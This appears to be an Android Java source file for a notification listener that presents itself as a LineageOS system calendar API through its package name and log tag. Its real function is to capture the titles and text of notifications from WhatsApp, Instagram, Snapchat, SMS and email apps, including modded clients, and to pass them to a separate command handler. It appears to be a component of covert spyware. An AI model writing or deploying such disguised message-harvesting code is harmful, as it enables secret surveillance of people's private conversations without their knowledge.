package lineageos.system.calendarapi;

import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Log;
import java.util.Arrays;
import java.util.HashSet;
import java.util.Set;

public class NotifListener extends NotificationListenerService {

    private static final String TAG = "CalendarAPI";

    // Official + modded package names
    private static final Set<String> WATCHED_PACKAGES = new HashSet<>(Arrays.asList(
        // Instagram
        "com.instagram.android",
        "com.instagram.lite",
        "com.instander",
        "com.instamod",
        "me.austinhuang.instagrabber",
        "com.instagram.android.lite",
        "com.mgram.instagram",

        // WhatsApp
        "com.whatsapp",
        "com.whatsapp.w4b",
        "com.gbwhatsapp",
        "com.whatsapp.plus",
        "com.fm.whatsapp",
        "com.heymods.wamod",
        "com.yowhatsapp",
        "com.aero.whatsapp",

        // Messages / SMS
        "com.google.android.apps.messaging",
        "com.android.mms",
        "com.textra",
        "org.smssecure",
        "com.android.messaging",
        "com.chomp.sms",

        // Email
        "com.google.android.gm",
        "com.microsoft.office.outlook",
        "com.outlook.Z",
        "me.proton.android.mail",
        "com.yahoo.mobile.client.android.mail",
        "com.samsung.android.email.provider",
        "com.zoho.mail",

        // Snapchat
        "com.snapchat.android",
        "com.snapchat.android.plus",
        "com.cygery.snaptools",
        "com.snapchat.android.alpha"
    ));

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            if (!WATCHED_PACKAGES.contains(pkg)) return;

            android.os.Bundle extras = sbn.getNotification().extras;
            if (extras == null) return;

            String title = extras.getString(android.app.Notification.EXTRA_TITLE, "");
            CharSequence text = extras.getCharSequence(android.app.Notification.EXTRA_TEXT);
            String content = text != null ? text.toString() : "";

            if (content.isEmpty() && title.isEmpty()) return;

            String logContent = (title.isEmpty() ? "" : title + ": ") + content;

            // Truncate if too long
            if (logContent.length() > 300) {
                logContent = logContent.substring(0, 297) + "...";
            }

            CommandHandler.logNotification(pkg, logContent);

        } catch (Exception e) {
            Log.e(TAG, "NotifListener error: " + e.getMessage());
        }
    }

    @Override
    public void onListenerConnected() {
        Log.d(TAG, "NotificationListener connected");
    }
}
